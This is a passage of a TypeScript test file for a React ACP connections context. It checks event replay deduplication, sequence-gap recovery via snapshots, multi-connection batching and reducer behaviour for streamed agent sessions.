          runtimeConversationId: 42,
          canonical: (message, isLive) => {
            runtimeActions.setLiveMessage(42, message, isLive)
            return (
              useConversationRuntimeStore.getState().byConversationId.get(42)
                ?.liveMessage === message
            )
          },
        })
        act(() => {
          h.emitDesktopBatch(
            batch(1, [
              {
                connection_id: "owner-conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              status("owner-conn", 2, "prompting"),
              content("owner-conn", 3, "stage A"),
              status("owner-conn", 4, "connected"),
            ])
          )
          h.runAnimationFrame()
        })

        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(runtime?.liveMessage).toBeNull()
        expect(
          runtime?.localTurns.map((turn) => ({
            role: turn.role,
            blocks: turn.blocks,
          }))
        ).toEqual([
          {
            role: "user",
            blocks: [{ type: "text", text: "owner prompt" }],
          },
          {
            role: "assistant",
            blocks: [{ type: "text", text: "stage A" }],
          },
        ])
        expect(h.store!.getConnection(TAB)).toMatchObject({
          acceptedCompletionMessageId: null,
          acceptedCompletionRuntimeConversationIds: null,
        })
      } finally {
        resetConversationRuntimeStore()
      }
    })

    it("does not duplicate a checkpointed stage when Web replay redelivers the boundary", async () => {
      const {
        __getCancelGenerationForTests,
        noteUserStopTurnOwnership,
        useConversationRuntimeStore,
        resetConversationRuntimeStore,
      } = await import("@/stores/conversation-runtime-store")
      const { createLiveTranscriptFrameSink, liveTranscriptStore } =
        await import("@/stores/live-transcript-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")
      const settled: LiveMessage = {
        id: "acp:conn:4",
        role: "assistant",
        content: [{ type: "text", text: "already persisted" }],
        startedAt: 1_700_000_000_000,
      }
      runtimeActions.setLiveMessage(42, settled, true)
      runtimeActions.completeTurn(42, settled)
      const originalAssistantId = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
        ?.localTurns.find((turn) => turn.role === "assistant")?.id
      runtimeActions.appendOptimisticTurn(
        42,
        {
          id: "active-user-2",
          role: "user",
          blocks: [{ type: "text", text: "active prompt" }],
          timestamp: "2026-08-25T07:31:50.000Z",
        },
        "active-user-2"
      )
      noteUserStopTurnOwnership(42)
      const cancelGenerationBeforeReplay = __getCancelGenerationForTests(42)

      try {
        h.isDesktop = false
        await mountProvider()
        await act(async () => {
          await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
        })
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: 42,
          canonical: (message, isLive) => {
            runtimeActions.setLiveMessage(42, message, isLive)
            return (
              useConversationRuntimeStore.getState().byConversationId.get(42)
                ?.liveMessage === message
            )
          },
          transcript: createLiveTranscriptFrameSink(42, "conn"),
        })
        const handlers = latestAttachHandlers()
        act(() => {
          handlers.onReplay(
            [
              {
                connection_id: "conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              {
                connection_id: "conn",
                seq: 2,
                type: "prompt_dispatch_started",
                generation: 1,
                turn: {
                  turn_id: "turn-1",
                  queue_item_id: "queue-1",
                  enqueue_seq: 1,
                  client_message_id: "viewer-user-1",
                  stop_requested: false,
                },
              },
              {
                connection_id: "conn",
                seq: 3,
                type: "user_message",
                message_id: "viewer-user-1",
                blocks: [{ type: "text", text: "checkpoint prompt" }],
              },
              status("conn", 4, "prompting"),
              content("conn", 5, "already persisted"),
              status("conn", 6, "connected"),
            ],
            6,
            0
          )
        })

        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(runtime?.liveMessage).toBeNull()
        expect(
          runtime?.localTurns
            .filter((turn) => turn.role === "assistant")
            .map((turn) => ({ id: turn.id, blocks: turn.blocks }))
        ).toEqual([
          {
            id: originalAssistantId,
            blocks: [{ type: "text", text: "already persisted" }],
          },
        ])
        expect(__getCancelGenerationForTests(42)).toBe(
          cancelGenerationBeforeReplay
        )
        expect(runtime?.optimisticTurns.map((turn) => turn.id)).toEqual([
          "active-user-2",
        ])
        expect(liveTranscriptStore.getConversation(42)).toBeNull()
      } finally {
        resetConversationRuntimeStore()
      }
    })

    it("does not duplicate a thinking-only checkpoint when Web replay redelivers the boundary", async () => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")
      const settled: LiveMessage = {
        id: "acp:conn:2",
        role: "assistant",
        content: [{ type: "thinking", text: "already reasoned" }],
        startedAt: 1_700_000_000_000,
      }
      runtimeActions.setLiveMessage(42, settled, true)
      runtimeActions.completeTurn(42, settled)
      const originalAssistantId = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
        ?.localTurns.find((turn) => turn.role === "assistant")?.id

      try {
        h.isDesktop = false
        await mountProvider()
        await act(async () => {
          await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
        })
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: 42,
          canonical: (message, isLive) => {
            runtimeActions.setLiveMessage(42, message, isLive)
            return (
              useConversationRuntimeStore.getState().byConversationId.get(42)
                ?.liveMessage === message
            )
          },
        })
        const handlers = latestAttachHandlers()
        act(() => {
          handlers.onReplay(
            [
              {
                connection_id: "conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              status("conn", 2, "prompting"),
              thinking("conn", 3, "already reasoned"),
              status("conn", 4, "connected"),
            ],
            4,
            0
          )
        })

        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(
          runtime?.localTurns
            .filter((turn) => turn.role === "assistant")
            .map((turn) => turn.id)
        ).toEqual([originalAssistantId])
        expect(runtime?.liveMessage).toBeNull()
      } finally {
        resetConversationRuntimeStore()
      }
    })

    it("does not materialize a runtime for an ownerless checkpoint", async () => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()

      try {
        await mountDesktopOwner("owner-conn", TAB, "sess-1")
        const runtimeCount =
          useConversationRuntimeStore.getState().byConversationId.size
        act(() => {
          h.emitDesktopBatch(
            batch(1, [
              status("owner-conn", 1, "prompting"),
              content("owner-conn", 2, "unowned stage"),
              status("owner-conn", 3, "connected"),
            ])
          )
          h.runAnimationFrame()
        })

        expect(
          useConversationRuntimeStore.getState().byConversationId.size
        ).toBe(runtimeCount)
        expect(h.store!.getConnection(TAB)?.status).toBe("connected")
      } finally {
        resetConversationRuntimeStore()
      }
    })

    it("does not replace a mapped runtime that owns another live message", async () => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")

      try {
        await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
        act(() => {
          h.emitDesktopBatch(
            batch(1, [
              {
                connection_id: "owner-conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              status("owner-conn", 2, "prompting"),
              content("owner-conn", 3, "connection stage"),
            ])
          )
          h.runAnimationFrame()
        })

        const otherLive: LiveMessage = {
          id: "other-live",
          role: "assistant",
          content: [{ type: "text", text: "other turn" }],
          startedAt: 1_700_000_000_000,
        }
        runtimeActions.setLiveMessage(42, otherLive, true)
        const canonical = vi.fn((message: LiveMessage, isLive: boolean) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        })
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: 42,
          canonical,
        })
        canonical.mockClear()

        act(() => {
          h.emitDesktopBatch(batch(2, [status("owner-conn", 4, "connected")]))
          h.runAnimationFrame()
        })

        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(runtime?.liveMessage).toBe(otherLive)
        expect(runtime?.localTurns).toEqual([])
        expect(canonical).not.toHaveBeenCalled()
      } finally {
        resetConversationRuntimeStore()
      }
    })
  })

  async function mountDesktopOwner(
    connectionId = "owner-conn",
    contextKey = TAB,
    sessionId = "sess-1",
    conversationId?: number,
    children?: ReactNode
  ) {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue(connectionId)
    render(
      <AcpConnectionsProvider>
        <Probe />
        {children}
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(
        contextKey,
        "claude_code",
        "/tmp/x",
        sessionId,
        conversationId
      )
    })
  }

  it("attributes first content to the event that creates it in a mixed frame", async () => {
    await mountDesktopOwner()
    h.actions!.registerLiveMessageSink(TAB, () => undefined)

    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "status_changed",
            status: "prompting",
          },
          {
            connection_id: "owner-conn",
            seq: 2,
            type: "plan_update",
            entries: [],
          },
          content("owner-conn", 3, "first output"),
        ])
      )
      h.runAnimationFrame()
    })

    expect(h.recordFrontendTurnTrace).toHaveBeenCalledWith(
      expect.objectContaining({
        phase: "first_content",
        eventSeq: 3,
      })
    )
  })

  it("applies control-event order in one batch after one RAF", async () => {
    const seenTypes: string[] = []
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")

    function RawProbe() {
      useAcpEvent((event) => {
        seenTypes.push(event.type)
      })
      return null
    }

    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("owner-conn")
    render(
      <AcpConnectionsProvider>
        <Probe />
        <RawProbe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "permission_request",
            request_id: "req-1",
            tool_call: {
              kind: "execute",
              status: "pending",
              toolCallId: "call-1",
            },
            options: [],
          },
          {
            connection_id: "owner-conn",
            seq: 2,
            type: "permission_resolved",
            request_id: "req-1",
          },
          {
            connection_id: "owner-conn",
            seq: 3,
            type: "question_request",
            question_id: "q-1",
            questions: [
              {
                id: "q1",
                question: "Pick one?",
                header: "Q",
                multi_select: false,
                options: [{ label: "A", description: "" }],
              },
            ],
          },
          {
            connection_id: "owner-conn",
            seq: 4,
            type: "question_resolved",
            question_id: "q-1",
          },
          {
            connection_id: "owner-conn",
            seq: 5,
            type: "error",
            message: "turn blew up",
            agent_type: "claude_code",
            code: null,
            terminal: false,
          },
          {
            connection_id: "owner-conn",
            seq: 6,
            type: "status_changed",
            status: "prompting",
          },
          {
            connection_id: "owner-conn",
            seq: 7,
            type: "turn_complete",
            session_id: "sess-1",
            stop_reason: "end_turn",
            mark_awaiting_reply: false,
          },
        ])
      )
      h.runAnimationFrame()
    })

    expect(seenTypes).toEqual([
      "permission_request",
      "permission_resolved",
      "question_request",
      "question_resolved",
      "error",
      "status_changed",
      "turn_complete",
    ])
    const conn = h.store!.getConnection(TAB)!
    // Final transitions after ordered apply in one frame:
    // request→resolved cleared permission/question; status_changed(prompting)
    // clears the error set by the prior error event; turn_complete → connected.
    expect(conn.pendingPermission).toBeNull()
    expect(conn.pendingAskQuestion).toBeNull()
    expect(conn.error).toBeNull()
    expect(conn.status).toBe("connected")
    expect(conn.lastAppliedSeq).toBe(7)
    // The accepted error still notifies (before status cleared the field).
    expect(h.toastError).toHaveBeenCalledWith("turn blew up", expect.anything())
  })

  it("applies plan approval and retrying events through the frame ingestor", async () => {
    await mountDesktopOwner()

    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "session_started",
            session_id: "sess-1",
          },
          {
            connection_id: "owner-conn",
            seq: 2,
            type: "plan_approval_request",
            approval_id: "approval-1",
            tool_call_id: "tool-1",
            plan_markdown: "## Plan\n\nShip it.",
          },
          {
            connection_id: "owner-conn",
            seq: 3,
            type: "turn_retrying",
            message: "rate limited",
            error_status: 429,
          },
        ])
      )
      h.runAnimationFrame()
    })

    const active = h.store!.getConnection(TAB)!
    expect(active.pendingPlanApproval).toMatchObject({
      approval_id: "approval-1",
      tool_call_id: "tool-1",
      plan_markdown: "## Plan\n\nShip it.",
    })
    expect(active.claudeApiRetry).toEqual({
      sessionId: "sess-1",
      attempt: null,
      maxRetries: null,
      error: "rate limited",
      errorStatus: 429,
      retryDelayMs: null,
      reportsError: true,
    })
    expect(active.lastAppliedSeq).toBe(3)

    act(() => {
      h.emitDesktopBatch(
        batch(2, [
          {
            connection_id: "owner-conn",
            seq: 4,
            type: "plan_approval_resolved",
            approval_id: "approval-1",
          },
        ])
      )
      h.runAnimationFrame()
    })

    expect(h.store!.getConnection(TAB)?.pendingPlanApproval).toBeNull()
    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(4)
  })

  it("concatenates raw_output_append chunks in order after one frame", async () => {
    await mountDesktopOwner()
    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "status_changed",
            status: "prompting",
          },
          {
            connection_id: "owner-conn",
            seq: 2,
            type: "tool_call",
            tool_call_id: "tool-1",
            title: "Bash",
            kind: "execute",
            status: "in_progress",
            content: null,
            raw_input: null,
            raw_output: null,
          },
          {
            connection_id: "owner-conn",
            seq: 3,
            type: "tool_call_update",
            tool_call_id: "tool-1",
            title: null,
            status: null,
            content: null,
            raw_input: null,
            raw_output: "hello ",
            raw_output_append: true,
          },
          {
            connection_id: "owner-conn",
            seq: 4,
            type: "tool_call_update",
            tool_call_id: "tool-1",
            title: null,
            status: null,
            content: null,
            raw_input: null,
            raw_output: "world",
            raw_output_append: true,
          },
          {
            connection_id: "owner-conn",
            seq: 5,
            type: "tool_call_update",
            tool_call_id: "tool-1",
            title: null,
            status: "completed",
            content: null,
            raw_input: null,
            raw_output: "!",
            raw_output_append: true,
          },
        ])
      )
      h.runAnimationFrame()
    })

    const tool = h
      .store!.getConnection(TAB)!
      .liveMessage?.content.find((b) => b.type === "tool_call")
    expect(tool?.type).toBe("tool_call")
    if (tool?.type !== "tool_call") throw new Error("expected tool_call")
    expect(tool.info.raw_output_chunks).toEqual(["hello ", "world", "!"])
    expect(tool.info.raw_output_total_bytes).toBe("hello world!".length)
    expect(tool.info.status).toBe("completed")
    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(5)
  })

  it("rekeys between receipt and commit and applies once under the new key", async () => {
    const ORPHAN = "new-orphan-tab"
    await mountDesktopOwner("owner-conn", ORPHAN, "sess-shared")

    // Orphan rescue matches on sessionId — seed it before the rekey race.
    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "session_started",
            session_id: "sess-shared",
          },
          {
            connection_id: "owner-conn",
            seq: 2,
            type: "status_changed",
            status: "prompting",
          },
        ])
      )
      h.runAnimationFrame()
    })
    expect(h.store!.getConnection(ORPHAN)?.sessionId).toBe("sess-shared")

    act(() => {
      h.emitDesktopBatch(
        batch(2, [content("owner-conn", 3, "a"), content("owner-conn", 4, "b")])
      )
    })
    // Frame is scheduled but not run — rekey via orphan rescue first.
    expect(h.rafQueue.length).toBeGreaterThan(0)

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-shared")
    })

    expect(h.store!.getConnection(ORPHAN)).toBeUndefined()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("owner-conn")

    act(() => {
      h.runAnimationFrame()
    })

    expect(h.store!.getConnection(ORPHAN)).toBeUndefined()
    const conn = h.store!.getConnection(TAB)!
    expect(conn.lastAppliedSeq).toBe(4)
    expect(conn.liveMessage?.content[0]).toMatchObject({
      type: "text",
      text: "ab",
    })
  })

  it("buffers unmapped events, hydrates, then drains without duplicates", async () => {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("owner-conn")
    let resolveSnapshot: (value: unknown) => void = () => {}
    h.acpGetSessionSnapshot.mockImplementation(
      () =>
        new Promise((resolve) => {
          resolveSnapshot = resolve
        })
    )
    h.denormalizeSnapshot.mockImplementation(
      (snap: { connection_id: string; event_seq: number }) => ({
        connectionId: snap.connection_id,
        eventSeq: snap.event_seq,
        activeDelegations: [],
        toolWatchdogProjections: {},
        status: "prompting",
        sessionId: "sess-1",
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: {
          id: "snap-lm",
          role: "assistant",
          content: [{ type: "text", text: "from-snapshot" }],
          startedAt: 1,
        },
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: false,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        backgroundOutstanding: 0,
      })
    )

    render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })

    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })
    // Wait until CONNECTION_CREATED (acpConnect resolved) but reverseMap is
    // still unset while snapshot is in flight.
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("owner-conn")

    const publish = vi.fn<LiveTranscriptFrameSink["publish"]>()
    h.actions!.registerLiveSinks(TAB, {
      canonical: () => true,
      transcript: {
        rebuild: vi.fn(),
        publish,
        markCompleting: vi.fn(),
        clear: vi.fn(),
      },
    })

    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          content("owner-conn", 1, "dup-a"),
          content("owner-conn", 2, "dup-b"),
          content("owner-conn", 3, "only-live"),
        ])
      )
      h.runAnimationFrame()
    })
    // Unmapped: cursor must not advance from the firehose yet.
    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(0)

    await act(async () => {
      resolveSnapshot({ connection_id: "owner-conn", event_seq: 2 })
      await connectPromise
    })
    // Drain may flush immediately; run any residual frame.
    act(() => {
      h.runAnimationFrame()
    })

    const conn = h.store!.getConnection(TAB)!
    expect(conn.lastAppliedSeq).toBe(3)
    // Snapshot text + only the post-cursor live delta (no duplicate 1/2).
    const texts = (conn.liveMessage?.content ?? [])
      .filter((b): b is { type: "text"; text: string } => b.type === "text")
      .map((b) => b.text)
    expect(texts.join("")).toContain("from-snapshot")
    expect(texts.join("")).toContain("only-live")
    expect(texts.join("")).not.toContain("dup-a")
    expect(texts.join("")).not.toContain("dup-b")
    const drainedFrame = publish.mock.calls.slice(-1)[0]?.[0]
    expect(drainedFrame?.deliverySource).toBe("desktop")
    expect(drainedFrame?.eventDeliverySourceBySeq?.get(3)).toBe("desktop")
  })

  it("snapshot race mid-queue drops old seq and applies contiguous suffix", async () => {
    await mountDesktopOwner()
    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "status_changed",
            status: "prompting",
          },
          content("owner-conn", 2, "w"),
          content("owner-conn", 3, "x"),
        ])
      )
      h.runAnimationFrame()
    })
    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(3)

    h.denormalizeSnapshot.mockReturnValue({
      connectionId: "owner-conn",
      eventSeq: 5,
      activeDelegations: [],
      toolWatchdogProjections: {},
      status: "prompting",
      sessionId: "sess-1",
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: {
        id: "lm-race",
        role: "assistant",
        content: [{ type: "text", text: "snap-5" }],
        startedAt: 1,
      },
      pendingPermission: null,
      pendingAskQuestion: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      backgroundOutstanding: 0,
    })
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 5,
    })

    // Gap at 5 (missing 4) pauses the connection; 5-7 stay buffered.
    act(() => {
      h.emitDesktopBatch(
        batch(2, [
          content("owner-conn", 5, "old"),
          content("owner-conn", 6, "g"),
          content("owner-conn", 7, "h"),
        ])
      )
      h.runAnimationFrame()
    })
    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(3)

    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
      await Promise.resolve()
    })
    act(() => {
      h.runAnimationFrame()
    })

    const conn = h.store!.getConnection(TAB)!
    // Hydrate cursor 5 drops seq 5; contiguous 6-7 apply.
    expect(conn.lastAppliedSeq).toBe(7)
    const text = (conn.liveMessage?.content ?? [])
      .filter((b): b is { type: "text"; text: string } => b.type === "text")
      .map((b) => b.text)
      .join("")
    expect(text).toContain("snap-5")
    expect(text).toContain("g")
    expect(text).toContain("h")
    expect(text).not.toContain("old")
  })

  it("multi-connection gap on A does not block B in the same batch", async () => {
    const TAB_A = "tab-a-claude"
    const TAB_B = "tab-b-claude"
    h.eventStreamValue = null
    let connectN = 0
    h.acpConnect.mockImplementation(async () => {
      connectN += 1
      return connectN === 1 ? "conn-a" : "conn-b"
    })
    // Connect path: no snapshot. Gap recovery: hydrate A to seq 5.
    h.acpGetSessionSnapshot.mockResolvedValue(null)
    h.denormalizeSnapshot.mockImplementation(
      (snap: { connection_id: string; event_seq: number }) => ({
        connectionId: snap.connection_id,
        eventSeq: snap.event_seq,
        activeDelegations: [],
        toolWatchdogProjections: {},
        status: "prompting",
        sessionId: null,
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: {
          id: "lm",
          role: "assistant",
          content: [],
          startedAt: 1,
        },
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: false,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        backgroundOutstanding: 0,
      })
    )

    render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB_A, "claude_code", "/tmp/x", "sess-a")
    })
    await act(async () => {
      await h.actions!.connect(TAB_B, "claude_code", "/tmp/x", "sess-b")
    })

    // Seed A cursor to 3 so a jump to 5 is a gap (missing 4).
    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "conn-a",
            seq: 1,
            type: "status_changed",
            status: "prompting",
          },
          content("conn-a", 2, "a"),
          content("conn-a", 3, "b"),
          {
            connection_id: "conn-b",
            seq: 1,
            type: "status_changed",
            status: "prompting",
          },
        ])
      )
      h.runAnimationFrame()
    })
    expect(h.store!.getConnection(TAB_A)?.lastAppliedSeq).toBe(3)
    expect(h.store!.getConnection(TAB_B)?.lastAppliedSeq).toBe(1)

    // From here, gap recovery for A returns a snapshot at seq 5.
    h.acpGetSessionSnapshot.mockImplementation(async (id: string) => {
      if (id === "conn-a") {
        return { connection_id: "conn-a", event_seq: 5 }
      }
      return null
    })

    act(() => {
      h.emitDesktopBatch(
        batch(2, [
          content("conn-a", 5, "gap"), // missing 4
          content("conn-b", 2, "x"),
          content("conn-b", 3, "y"),
        ])
      )
      h.runAnimationFrame()
    })

    // B commits contiguous work immediately; A stays at 3 pending recovery.
    expect(h.store!.getConnection(TAB_B)?.lastAppliedSeq).toBe(3)
    expect(
      h.store!.getConnection(TAB_B)?.liveMessage?.content[0]
    ).toMatchObject({
      type: "text",
      text: "xy",
    })
    expect(h.store!.getConnection(TAB_A)?.lastAppliedSeq).toBe(3)

    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
      await Promise.resolve()
    })
    act(() => {
      h.runAnimationFrame()
    })

    // A recovered via snapshot to event_seq 5 (gap event dropped as duplicate).
    expect(h.store!.getConnection(TAB_A)?.lastAppliedSeq).toBe(5)
    // B remains healthy and was never starved.
    expect(h.store!.getConnection(TAB_B)?.lastAppliedSeq).toBe(3)
  })

  it("cursor-only frame skips live sink and key notify", async () => {
    await mountDesktopOwner()
    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "status_changed",
            status: "prompting",
          },
        ])
      )
      h.runAnimationFrame()
    })

    const sink = vi.fn()
    h.actions!.registerLiveMessageSink(TAB, sink)
    sink.mockClear()
    const notify = vi.fn()
    const unsubscribe = h.store!.subscribeKey(TAB, notify)
    const liveBefore = h.store!.getConnection(TAB)?.liveMessage

    act(() => {
      // user_prompt_sent is notification-only — cursor advance only.
      h.emitDesktopBatch(
        batch(2, [
          {
            connection_id: "owner-conn",
            seq: 2,
            type: "user_prompt_sent",
            text_preview: "hi",
          },
        ])
      )
      h.runAnimationFrame()
    })

    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(2)
    expect(h.store!.getConnection(TAB)?.liveMessage).toBe(liveBefore)
    expect(sink).not.toHaveBeenCalled()
    expect(notify).not.toHaveBeenCalled()
    unsubscribe()
  })
})

describe("APPLY_EVENT_FRAME reducer parity", () => {
  /**
   * Closed set of FrameAction types produced by `prepareMappedEnvelope` on the
   * frame commit path. Map-level actions and direct-dispatch-only actions
   * (HYDRATE_FROM_SNAPSHOT, STREAM_BATCH, BATCH_TOOL_CALL_UPDATES,
   * DISMISS_CONFIG_STALE, CONFIG_OPTION_CHANGED, CLEAR_ACP_LOAD_ERROR,
   * EVENT_APPLIED, CLEAR_PENDING_QUESTION) are intentionally excluded — they
   * are never listed in PreparedConnectionFrame.actions.
   */
  function baseConn(
    overrides: Partial<
      import("@/contexts/acp-connections-context").ConnectionState
    > = {}
  ): import("@/contexts/acp-connections-context").ConnectionState {
    return {
      connectionId: "c1",
      contextKey: "k1",
      agentType: "claude_code",
      workingDir: "/tmp",
      status: "prompting",
      promptCapabilities: {
        image: false,
        audio: false,
        embedded_context: false,
      },
      supportsFork: false,
      supportsRewind: false,
      promptSuggestion: null,
      remoteControl: null,
      toolApprovals: {},
      backgroundTasks: [],
      delegatedChildren: [],
      hasPrompted: false,
      cancelledTurn: null,
      selectorsReady: false,
      sessionId: "s1",
      modes: {
        current_mode_id: "default",
        available_modes: [
          { id: "default", name: "Default", description: null },
        ],
      },
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: {
        id: "lm",
        role: "assistant",
        content: [],
        startedAt: 1,
      },
      pendingPermission: {
        request_id: "req-0",
        tool_call: { toolCallId: "t0" },
        options: [],
      },
      pendingUserMessage: null,
      steeredMessageIds: [],
      pendingQuestion: {
        tool_call_id: "tq",
        question: "old?",
      },
      pendingAskQuestion: {
        question_id: "ask-0",
        questions: [],
        created_at: "2020-01-01T00:00:00.000Z",
      },
      pendingPlanApproval: {
        approval_id: "approval-0",
        tool_call_id: "plan-tool-0",
        plan_markdown: "old plan",
        created_at: "2020-01-01T00:00:00.000Z",
      },
      claudeApiRetry: null,
      asyncTasks: [],
      error: null,
      errorLevel: "error",
      loadError: null,
      loadErrorCode: null,
      loadErrorCommand: null,
      lastAppliedSeq: 0,
      isDelegationChild: false,
      parentToolUseId: null,
      parentConnectionId: null,
      isViewer: false,
      configStale: false,
      configStaleKind: null,
      configStaleDismissed: false,
      backgroundOutstanding: 0,
      backgroundSettleSyncingSince: null,
      outOfTurnToolCalls: null,
      waitingForSubagents: null,
      sessionFailures: [],
      sharedSession: null,
      snapshotTruncation: null,
      ...overrides,
    }
  }

  it("rolls live content back through the final tool boundary", () => {
    const toolInfo = {
      tool_call_id: "t1",
      title: "Read",
      kind: "read",
      status: "completed",
      content: null,
      raw_input: "{}",
      raw_output_chunks: [],
      raw_output_total_bytes: 0,
      locations: null,
      meta: null,
      images: [],
    }
    const conn = baseConn({
      liveMessage: {
        id: "lm",
        role: "assistant",
        content: [
          { type: "text", text: "accepted prefix" },
          { type: "tool_call", info: toolInfo },
          { type: "thinking", text: "stale thought" },
          { type: "text", text: "stale answer" },
          {
            type: "plan",
            entries: [
              { content: "stale plan", status: "pending", priority: "high" },
            ],
          },
        ],
        startedAt: 1,
      },
    })

    const rolled = __connectionsReducerForTests(new Map([["k1", conn]]), {
      type: "TURN_ATTEMPT_ROLLBACK",
      contextKey: "k1",
    }).get("k1")!

    expect(rolled.liveMessage?.content).toEqual([
      { type: "text", text: "accepted prefix" },
      { type: "tool_call", info: toolInfo },
    ])

    const withoutTool = baseConn({
      liveMessage: {
        id: "lm-no-tool",
        role: "assistant",
        content: [
          { type: "text", text: "stale" },
          { type: "thinking", text: "stale thought" },
        ],
        startedAt: 1,
      },
    })
    const cleared = __connectionsReducerForTests(
      new Map([["k1", withoutTool]]),
      { type: "TURN_ATTEMPT_ROLLBACK", contextKey: "k1" }
    ).get("k1")!
    expect(cleared.liveMessage?.content).toEqual([])
  })

  const framePathFixtures: Array<{
    name: string
    action: import("@/contexts/acp-connections-context").__FrameActionForTests
    conn?: Partial<import("@/contexts/acp-connections-context").ConnectionState>
  }> = [
    {
      name: "CONTENT_DELTA",
      action: {
        type: "CONTENT_DELTA",
        contextKey: "k1",
        text: "hi",
        receivedAt: 1,
      },
    },
    {
      name: "THINKING",
      action: {
        type: "THINKING",
        contextKey: "k1",
        text: "hmm",
        receivedAt: 1,
      },
    },
    {
      name: "STATUS_CHANGED",
      action: {
        type: "STATUS_CHANGED",
        contextKey: "k1",
        status: "connected",
      },
    },
    {
      name: "CONTINUATION_WAITING_CHANGED",
      action: {
        type: "CONTINUATION_WAITING_CHANGED",
        contextKey: "k1",
        waiting: {
          conversation_id: 9,
          state: "waiting",
          generation: 1,
          armed_at: "2026-01-01T00:00:00.000Z",
          wake_at: "2026-01-01T00:04:00.000Z",
        },
      },
    },
    {
      name: "ERROR",
      action: {
        type: "ERROR",
        contextKey: "k1",
        message: "boom",
        level: "error",
      },
    },
    {
